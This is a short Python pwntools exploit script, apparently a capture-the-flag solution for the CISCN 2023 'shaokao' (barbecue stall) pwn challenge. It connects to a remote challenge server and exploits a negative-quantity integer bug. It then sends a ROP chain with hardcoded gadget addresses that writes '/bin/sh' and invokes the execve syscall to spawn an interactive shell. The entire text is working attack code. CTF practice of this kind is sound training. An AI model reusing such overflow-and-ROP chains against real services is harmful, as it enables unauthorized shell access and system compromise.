from pwn import *
context(os = 'linux', log_level = 'debug')
io = remote('node4.anna.nssctf.cn', '28808')
p = ELF(r"E:\ctf\pwn\[CISCN 2023 初赛]烧烤摊儿\shaokao")

io.sendlineafter(b'> ', b'2')
io.sendline(b'1')
io.sendline(b'-999999')
io.sendline(b'4')
io.sendline(b'5')

syscall         = 0x0000000000402404
pop_rdi_ret     = 0x000000000040264f
pop_rdx_rbx_ret = 0x00000000004a404b
pop_rsi_ret     = 0x000000000040a67e
name            = 0x00000000004E60F0
pop_rax_ret     = 0x0000000000458827
ret             = 0x000000000040101a
payload = b'/bin/sh\x00' + b'a' * 0x20 + p64(pop_rax_ret) + p64(59) + p64(pop_rdi_ret) + p64(name) + p64(pop_rsi_ret) + p64(0) + p64(pop_rdx_rbx_ret) + p64(0) + p64(0) + p64(syscall)
io.sendlineafter("请赐名：\n", payload)

io.interactive()